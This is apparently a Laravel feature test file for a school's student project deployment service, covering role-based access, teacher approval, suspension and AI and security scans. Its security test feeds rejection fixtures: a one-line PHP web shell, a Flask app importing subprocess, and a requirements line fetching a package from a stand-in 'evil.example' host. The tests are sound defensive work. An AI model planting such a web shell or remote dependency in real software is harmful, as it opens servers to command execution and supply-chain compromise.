<?php

namespace Tests\Feature;

use App\Models\Degree;
use App\Models\StudentDeployment;
use App\Models\Subject;
use App\Models\User;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Http\UploadedFile;
use Illuminate\Support\Facades\File;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Http;
use Spatie\Permission\Models\Role;
use Tests\TestCase;
use ZipArchive;

class StudentProjectDeploymentTest extends TestCase
{
    use RefreshDatabase;

    private User $csTeacher;
    private User $mathTeacher;
    private User $infoStudent;
    private User $nonInfoStudent;
    private string $tempSitesRoot;

    protected function setUp(): void
    {
        parent::setUp();
        \Illuminate\Support\Facades\Cache::flush();

        foreach (['superadmin', 'admin', 'teacher', 'student', 'parent', 'boursier'] as $role) {
            Role::findOrCreate($role, 'web');
        }

        $this->tempSitesRoot = storage_path('framework/testing/student-sites-' . uniqid());
        config()->set('services.student_deploy.sites_root', $this->tempSitesRoot);
        config()->set('services.student_deploy.showcase_dir', $this->tempSitesRoot . DIRECTORY_SEPARATOR . 'showcase');
        config()->set('services.student_deploy.flask_driver', 'mock');
        config()->set('services.student_deploy.domain', 'takwa-projets.com');
        config()->set('services.student_deploy.scheme', 'https');

        $degree = Degree::firstOrCreate(['slug' => 'tronc-commun'], ['name' => 'Tronc Commun']);
        $infoSub = Subject::firstOrCreate(['code' => 'INFO'], ['name' => 'Informatique']);
        $mathSub = Subject::firstOrCreate(['code' => 'MATH'], ['name' => 'Mathématiques']);

        $this->csTeacher = new User();
        $this->csTeacher->forceFill([
            'firstname'               => 'Prof',
            'lastname'                => 'Info',
            'email'                   => 'prof.info@takwa.com',
            'password'                => Hash::make('Pass12345'),
            'role'                    => 'teacher',
            'subject_id'              => $infoSub->id,
            'has_informatique_access' => true,
            'is_approved'             => true,
            'approval_status'         => 'approved',
        ])->save();
        $this->csTeacher->syncRoleEverywhere('teacher');

        $this->mathTeacher = new User();
        $this->mathTeacher->forceFill([
            'firstname'               => 'Prof',
            'lastname'                => 'Maths',
            'email'                   => 'prof.maths@takwa.com',
            'password'                => Hash::make('Pass12345'),
            'role'                    => 'teacher',
            'subject_id'              => $mathSub->id,
            'has_informatique_access' => false,
            'is_approved'             => true,
            'approval_status'         => 'approved',
        ])->save();
        $this->mathTeacher->syncRoleEverywhere('teacher');

        $this->infoStudent = new User();
        $this->infoStudent->forceFill([
            'firstname'               => 'Youssef',
            'lastname'                => 'Alami',
            'email'                   => 'youssef.alami@takwa.com',
            'password'                => Hash::make('Pass12345'),
            'role'                    => 'student',
            'degree_id'               => $degree->id,
            'has_informatique_access' => true,
            'is_approved'             => true,
            'approval_status'         => 'approved',
        ])->save();
        $this->infoStudent->syncRoleEverywhere('student');

        $this->nonInfoStudent = new User();
        $this->nonInfoStudent->forceFill([
            'firstname'               => 'Other',
            'lastname'                => 'Student',
            'email'                   => 'other.student@takwa.com',
            'password'                => Hash::make('Pass12345'),
            'role'                    => 'student',
            'degree_id'               => $degree->id,
            'has_informatique_access' => false,
            'is_approved'             => true,
            'approval_status'         => 'approved',
        ])->save();
        $this->nonInfoStudent->syncRoleEverywhere('student');
    }

    protected function tearDown(): void
    {
        if (File::isDirectory($this->tempSitesRoot)) {
            File::deleteDirectory($this->tempSitesRoot);
        }
        $staging = storage_path('app/student-deployments/staging/' . $this->infoStudent->id);
        if (File::isDirectory($staging)) {
            File::deleteDirectory($staging);
        }
        parent::tearDown();
    }

    public function test_rbac_blocks_non_informatique_students_and_non_cs_teachers(): void
    {
        $this->actingAs($this->nonInfoStudent, 'sanctum')
            ->getJson('/api/student-projects/me')
            ->assertStatus(403);

        $this->actingAs($this->mathTeacher, 'sanctum')
            ->getJson('/api/teacher/student-projects')
            ->assertStatus(403);

        $this->actingAs($this->infoStudent, 'sanctum')
            ->getJson('/api/student-projects/me')
            ->assertOk()
            ->assertJsonPath('reserved_slug', 'youssef-alami')
            ->assertJsonPath('target_url', 'https://youssef-alami.takwa-projets.com');
    }

    public function test_static_web_deploy_requires_teacher_approval_before_going_live(): void
    {
        $deployRes = $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Mon Portfolio',
                'description'  => 'Site vitrine HTML/CSS',
                'project_type' => 'static_web',
                'inline_files' => [
                    'index.html' => '<!doctype html><html><body><h1>Bonjour Takwa</h1></body></html>',
                    'style.css'  => 'body { color: navy; }',
                ],
            ]);

        $deployRes->assertCreated()
            ->assertJsonPath('data.slug', 'youssef-alami')
            ->assertJsonPath('data.status', 'pending_review')
            ->assertJsonPath('data.live_url', 'https://youssef-alami.takwa-projets.com');

        $deploymentId = $deployRes->json('data.id');

        // Not yet live & showcase is NEVER public (404 on old public endpoint, 401 unauthenticated, 403 for students)
        $this->assertFalse(File::exists($this->tempSitesRoot . '/youssef-alami/index.html'));
        $this->getJson('/api/public/student-projects')->assertStatus(404);
        $this->actingAs($this->infoStudent, 'sanctum')
            ->getJson('/api/staff/student-projects/showcase')
            ->assertStatus(403);
        $this->app['auth']->forgetGuards();
        $this->getJson('/api/staff/student-projects/showcase')->assertStatus(401);
        $this->actingAs($this->csTeacher, 'sanctum')
            ->getJson('/api/staff/student-projects/showcase')
            ->assertOk()
            ->assertJsonCount(0, 'data');

        // Teacher can preview staged site safely with sandbox CSP header
        $preview = $this->actingAs($this->csTeacher, 'sanctum')
            ->get("/api/teacher/student-projects/{$deploymentId}/preview/index.html");
        $preview->assertOk();
        $this->assertStringContainsString('Bonjour Takwa', $preview->getContent());
        $this->assertStringContainsString('sandbox', (string) $preview->headers->get('Content-Security-Policy'));

        // Teacher approves -> published live + showcase regenerated
        $this->actingAs($this->csTeacher, 'sanctum')
            ->postJson("/api/teacher/student-projects/{$deploymentId}/approve", [
                'review_feedback' => 'Excellent travail !',
            ])
            ->assertOk()
            ->assertJsonPath('data.status', 'published');

        $this->assertTrue(File::exists($this->tempSitesRoot . '/youssef-alami/index.html'));
        $this->assertTrue(File::exists($this->tempSitesRoot . '/showcase/index.html'));
        // Showcase HTML on takwa-projets.com must NEVER expose student projects publicly
        $showcaseHtml = File::get($this->tempSitesRoot . '/showcase/index.html');
        $this->assertStringNotContainsString('Mon Portfolio', $showcaseHtml);
        $this->assertStringNotContainsString('youssef-alami.takwa-projets.com', $showcaseHtml);

        // Non-Informatique teachers (e.g. Math) CANNOT view the student projects showcase (403)
        $this->actingAs($this->mathTeacher, 'sanctum')
            ->getJson('/api/staff/student-projects/showcase')
            ->assertStatus(403);

        // Informatique teacher CAN view the private showcase gallery
        $this->actingAs($this->csTeacher, 'sanctum')
            ->getJson('/api/staff/student-projects/showcase')
            ->assertOk()
            ->assertJsonCount(1, 'data')
            ->assertJsonPath('data.0.live_url', 'https://youssef-alami.takwa-projets.com');

        // Once published, student CANNOT deploy another project (1 deployed project per student -> 409)
        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Mon Portfolio v2',
                'project_type' => 'static_web',
                'inline_files' => [
                    'index.html' => '<!doctype html><html><body><h1>Version 2</h1></body></html>',
                ],
            ])
            ->assertStatus(409)
            ->assertJsonPath('error', 'already_published_locked');

        // Student CANNOT self-delete a published project (403)
        $this->actingAs($this->infoStudent, 'sanctum')
            ->deleteJson('/api/student-projects/me')
            ->assertStatus(403)
            ->assertJsonPath('error', 'cannot_delete_published_project');

        // GET /me reports locked_because_published = true, can_redeploy = false
        $this->actingAs($this->infoStudent, 'sanctum')
            ->getJson('/api/student-projects/me')
            ->assertOk()
            ->assertJsonPath('locked_because_published', true)
            ->assertJsonPath('can_redeploy', false);

        // Only after CS Teacher deletes the published project can the student deploy a new one
        $this->actingAs($this->csTeacher, 'sanctum')
            ->deleteJson("/api/teacher/student-projects/{$deploymentId}")
            ->assertOk();

        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Mon Nouveau Projet',
                'project_type' => 'static_web',
                'inline_files' => [
                    'index.html' => '<!doctype html><html><body><h1>Nouveau Projet</h1></body></html>',
                ],
            ])
            ->assertCreated()
            ->assertJsonPath('data.status', 'pending_review');
    }

    public function test_security_blocks_php_dotfiles_and_dangerous_python_code(): void
    {
        // Blocks .php file inside static web project
        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Bad PHP',
                'project_type' => 'static_web',
                'inline_files' => [
                    'index.html' => '<h1>Hi</h1>',
                    'shell.php'  => '<?php system($_GET["c"]); ?>',
                ],
            ])
            ->assertStatus(422);

        // Blocks subprocess in Python Flask
        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Bad Flask',
                'project_type' => 'python_flask',
                'inline_files' => [
                    'app.py' => "import subprocess\nfrom flask import Flask\napp = Flask(__name__)\n",
                ],
            ])
            ->assertStatus(422);

        // Blocks external VCS / pip flags in requirements.txt
        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Bad Reqs',
                'project_type' => 'python_flask',
                'inline_files' => [
                    'app.py'           => "from flask import Flask\napp = Flask(__name__)\n",
                    'requirements.txt' => "flask\ngit+https://evil.example/pkg.git\n",
                ],
            ])
            ->assertStatus(422);
    }

    public function test_python_flask_zip_deploy_approval_and_suspension(): void
    {
        $zipPath = storage_path('framework/testing/flask-demo-' . uniqid() . '.zip');
        $zip = new ZipArchive();
        $zip->open($zipPath, ZipArchive::CREATE | ZipArchive::OVERWRITE);
        // Simulate real VS Code folder ZIP containing .git, .venv, __pycache__, README.md, JSON & pip freeze requirements.txt
        $zip->addFromString('mon-flask/.git/HEAD', 'ref: refs/heads/main');
        $zip->addFromString('mon-flask/.venv/lib/site.py', '# ignored virtualenv file');
        $zip->addFromString('mon-flask/__pycache__/app.cpython-311.pyc', 'binary');
        $zip->addFromString('mon-flask/README.md', '# Mon Projet Bibliotheque');
        $zip->addFromString('mon-flask/oeuvres.json', '[]');
        $zip->addFromString('mon-flask/app.py', "from flask import Flask\napp = Flask(__name__)\n@app.route('/')\ndef home():\n    return 'Hello Flask'\n");
        $zip->addFromString('mon-flask/templates/index.html', '<h1>Flask App</h1>');
        $zip->addFromString('mon-flask/requirements.txt', "Flask==3.1.3\ncertifi==2025.8.3\ncolorama==0.4.6\ngunicorn==23.0.0\n");
        $zip->close();

        try {
            $uploaded = new UploadedFile($zipPath, 'mon-flask.zip', 'application/zip', null, true);

            $res = $this->actingAs($this->infoStudent, 'sanctum')
                ->post('/api/student-projects/deploy', [
                    'title'        => 'App Flask Calcul',
                    'project_type' => 'python_flask',
                    'archive'      => $uploaded,
                ], ['Accept' => 'application/json']);

            $res->assertCreated()
                ->assertJsonPath('data.project_type', 'python_flask')
                ->assertJsonPath('data.entry_file', 'app.py')
                ->assertJsonPath('data.status', 'pending_review');

            $id = $res->json('data.id');

            // Teacher approves -> allocates loopback port & marks running
            $approve = $this->actingAs($this->csTeacher, 'sanctum')
                ->postJson("/api/teacher/student-projects/{$id}/approve");

            $approve->assertOk()
                ->assertJsonPath('data.status', 'published')
                ->assertJsonPath('data.runtime_status', 'running');

            $port = $approve->json('data.assigned_port');
            $this->assertGreaterThanOrEqual(20001, $port);
            $this->assertLessThanOrEqual(20250, $port);

            // Teacher suspends -> removes live files & stops runtime
            $this->actingAs($this->csTeacher, 'sanctum')
                ->postJson("/api/teacher/student-projects/{$id}/suspend", [
                    'review_feedback' => 'Maintenance demandée',
                ])
                ->assertOk()
                ->assertJsonPath('data.status', 'suspended')
                ->assertJsonPath('data.runtime_status', 'stopped');

            $this->assertFalse(File::exists($this->tempSitesRoot . '/youssef-alami/app.py'));
        } finally {
            @unlink($zipPath);
        }
    }

    public function test_teacher_and_student_ai_audit_detects_linux_casing_and_calls_gemini(): void
    {
        config()->set('services.smart_scan.gemini.api_key', 'test-fake-gemini-key');
        config()->set('services.smart_scan.gemini.model', 'gemini-2.5-flash');

        Http::fake([
            'generativelanguage.googleapis.com/*' => Http::response([
                'candidates' => [[
                    'content' => [
                        'parts' => [[
                            'text' => json_encode([
                                'verdict'         => 'ready',
                                'score'           => 94,
                                'security_status' => 'safe',
                                'summary_teacher' => 'Projet propre, aucune faille détectée.',
                                'summary_student' => 'Très bon travail !',
                                'issues'          => [],
                            ]),
                        ]],
                    ],
                ]],
            ], 200),
        ]);

        // 1. Deploy project with a Linux case mismatch (href="Style.css" vs actual "style.css")
        $badDeploy = $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Site Casse Bug',
                'project_type' => 'static_web',
                'inline_files' => [
                    'index.html' => '<!doctype html><html><head><link rel="stylesheet" href="Style.css"></head><body><h1>Test</h1></body></html>',
                    'style.css'  => 'body { color: red; }',
                ],
            ])
            ->assertCreated();

        $id = $badDeploy->json('data.id');

        // Teacher runs AI scan -> deterministic Linux case error MUST keep verdict=blocked even when Gemini returns ready
        $scanBad = $this->actingAs($this->csTeacher, 'sanctum')
            ->postJson("/api/teacher/student-projects/{$id}/ai-scan")
            ->assertOk()
            ->assertJsonPath('report.ai_used', true)
            ->assertJsonPath('report.verdict', 'blocked')
            ->assertJsonPath('data.ai_verdict', 'blocked');

        $this->assertStringContainsString('Style.css', json_encode($scanBad->json('report.issues')));

        // 2. Student fixes the casing and re-deploys -> AI audit resets to null, then student runs AI self-check -> ready
        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Site Propre',
                'project_type' => 'static_web',
                'inline_files' => [
                    'index.html' => '<!doctype html><html><head><link rel="stylesheet" href="style.css"></head><body><h1>Test</h1></body></html>',
                    'style.css'  => 'body { color: green; }',
                ],
            ])
            ->assertOk()
            ->assertJsonPath('data.ai_verdict', null);

        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/me/ai-check')
            ->assertOk()
            ->assertJsonPath('report.verdict', 'ready')
            ->assertJsonPath('report.ai_used', true)
            ->assertJsonPath('data.ai_verdict', 'ready');
    }

    public function test_cs_teacher_can_lock_and_unlock_student_deploy_access(): void
    {
        // Non-CS teacher cannot toggle lock
        $this->actingAs($this->mathTeacher, 'sanctum')
            ->patchJson('/api/teacher/student-projects/settings', ['enabled' => false])
            ->assertStatus(403);

        // CS teacher locks student web project deployment
        $this->actingAs($this->csTeacher, 'sanctum')
            ->patchJson('/api/teacher/student-projects/settings', ['enabled' => false])
            ->assertOk()
            ->assertJsonPath('deploy_enabled', false);

        // Student sees deploy_enabled=false and cannot deploy
        $this->actingAs($this->infoStudent, 'sanctum')
            ->getJson('/api/student-projects/me')
            ->assertOk()
            ->assertJsonPath('deploy_enabled', false);

        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Blocked Site',
                'project_type' => 'static_web',
                'inline_files' => ['index.html' => '<h1>Blocked</h1>'],
            ])
            ->assertStatus(403)
            ->assertJsonPath('error', 'student_deploy_locked');

        // CS teacher unlocks -> student can deploy again
        $this->actingAs($this->csTeacher, 'sanctum')
            ->patchJson('/api/teacher/student-projects/settings', ['enabled' => true])
            ->assertOk()
            ->assertJsonPath('deploy_enabled', true);

        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'Allowed Site',
                'project_type' => 'static_web',
                'inline_files' => ['index.html' => '<h1>Allowed</h1>'],
            ])
            ->assertCreated();

        $deploymentId = StudentDeployment::where('user_id', $this->infoStudent->id)->value('id');

        // Non-Informatique teacher CANNOT delete a student project
        $this->actingAs($this->mathTeacher, 'sanctum')
            ->deleteJson("/api/teacher/student-projects/{$deploymentId}")
            ->assertStatus(403);

        // Informatique teacher CAN delete a student project permanently
        $this->actingAs($this->csTeacher, 'sanctum')
            ->deleteJson("/api/teacher/student-projects/{$deploymentId}")
            ->assertOk();

        $this->assertDatabaseMissing('student_deployments', ['id' => $deploymentId]);
    }

    public function test_teacher_server_security_audit_detects_risks_and_returns_step_by_step_student_guidance(): void
    {
        config()->set('services.smart_scan.driver', 'mock');

        // Student submits a Flask app with SSTI (render_template_string), os.environ access & write on /app:ro
        $res = $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'App Flask À Auditer',
                'project_type' => 'python_flask',
                'inline_files' => [
                    'app.py' => implode("\n", [
                        'import os',
                        'from flask import Flask, render_template_string',
                        'app = Flask(__name__)',
                        '@app.route("/")',
                        'def home():',
                        '    secret = os.environ.get("APP_KEY")',
                        '    open("notes.txt", "w").write("test")',
                        '    return render_template_string("<h1>Hello</h1>")',
                    ]),
                ],
            ])
            ->assertCreated();

        $id = (int) $res->json('data.id');

        // Non-CS teacher CANNOT run security audit
        $this->actingAs($this->mathTeacher, 'sanctum')
            ->postJson("/api/teacher/student-projects/{$id}/security-scan")
            ->assertStatus(403);

        // CS teacher runs dedicated 2-layer Server & Infrastructure Security Audit
        $scan = $this->actingAs($this->csTeacher, 'sanctum')
            ->postJson("/api/teacher/student-projects/{$id}/security-scan")
            ->assertOk()
            ->assertJsonPath('report.security_status', 'danger')
            ->assertJsonPath('report.safe_to_publish', false)
            ->assertJsonPath('data.security_status', 'danger');

        $findings = $scan->json('report.findings');
        $this->assertNotEmpty($findings);
        $this->assertNotEmpty($findings[0]['what_happened']);
        $this->assertNotEmpty($findings[0]['server_impact']);
        $this->assertNotEmpty($findings[0]['student_steps']);
        $this->assertNotEmpty($scan->json('report.infra_checks'));
        $this->assertCount(5, $scan->json('report.pillars'));
        $this->assertNotEmpty($scan->json('report.teacher_guidance_message'));
        $this->assertNotEmpty($scan->json('report.next_deploy_checklist'));

        // Teacher rejects with guidance -> student CAN resubmit a corrected version (since not yet published)
        $this->actingAs($this->csTeacher, 'sanctum')
            ->postJson("/api/teacher/student-projects/{$id}/reject", [
                'review_feedback' => $scan->json('report.teacher_guidance_message'),
            ])
            ->assertOk()
            ->assertJsonPath('data.status', 'rejected');

        $this->actingAs($this->infoStudent, 'sanctum')
            ->postJson('/api/student-projects/deploy', [
                'title'        => 'App Flask Corrigée',
                'project_type' => 'python_flask',
                'inline_files' => [
                    'app.py' => "from flask import Flask, render_template\napp = Flask(__name__)\n@app.route('/')\ndef home():\n    return render_template('index.html')\n",
                    'templates/index.html' => '<!doctype html><html><body><h1>Propre</h1></body></html>',
                ],
            ])
            ->assertOk()
            ->assertJsonPath('data.status', 'pending_review')
            ->assertJsonPath('data.security_status', null);

        // Re-running security scan on the clean project now passes as safe!
        $this->actingAs($this->csTeacher, 'sanctum')
            ->postJson("/api/teacher/student-projects/{$id}/security-scan")
            ->assertOk()
            ->assertJsonPath('report.security_status', 'safe')
            ->assertJsonPath('report.safe_to_publish', true);
    }
}
